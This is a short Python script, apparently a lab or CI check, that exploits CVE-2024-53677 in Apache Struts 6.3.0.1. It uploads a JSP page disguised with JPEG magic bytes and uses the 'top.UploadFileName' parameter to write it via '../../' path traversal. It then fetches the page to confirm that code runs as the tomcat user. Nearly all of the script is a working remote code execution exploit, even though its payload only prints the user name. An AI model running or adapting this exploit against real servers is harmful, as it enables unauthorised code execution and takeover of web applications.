#!/usr/bin/env python3
"""Targeted, harmless validation of the real Struts 6.3.0.1 legacy upload binding path."""
import argparse
import urllib.request


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--base-url", default="http://127.0.0.1:18080")
    args = parser.parse_args()
    base = args.base_url.rstrip("/")
    boundary = "----TTPStruttedCVEProbe"
    jsp = b'<%@ page contentType="text/plain" %><% out.print("TTP_STRUTS_PROBE:" + System.getProperty("user.name")); %>'
    file_bytes = b"\xff\xd8\xff" + jsp
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="Upload"; filename="probe.jpg"\r\n'
        "Content-Type: image/jpeg\r\n\r\n"
    ).encode() + file_bytes + (
        f"\r\n--{boundary}\r\n"
        'Content-Disposition: form-data; name="top.UploadFileName"\r\n\r\n'
        "../../strutted-ci-probe.jsp"
        f"\r\n--{boundary}--\r\n"
    ).encode()
    req = urllib.request.Request(
        base + "/upload.action",
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    )
    with urllib.request.urlopen(req, timeout=15) as response:
        upload_page = response.read().decode("utf-8", "replace")
        assert response.status == 200, "Upload action did not complete"
        assert "Your image is ready" in upload_page, "Legacy upload action rejected the probe"
    with urllib.request.urlopen(base + "/strutted-ci-probe.jsp", timeout=15) as response:
        result = response.read().decode("utf-8", "replace")
        assert response.status == 200
        assert "TTP_STRUTS_PROBE:tomcat" in result, "Uploaded JSP did not execute as Tomcat"
    print("CVE-2024-53677 legacy Struts upload path: PASS (JSP executed as tomcat)")


if __name__ == "__main__":
    main()
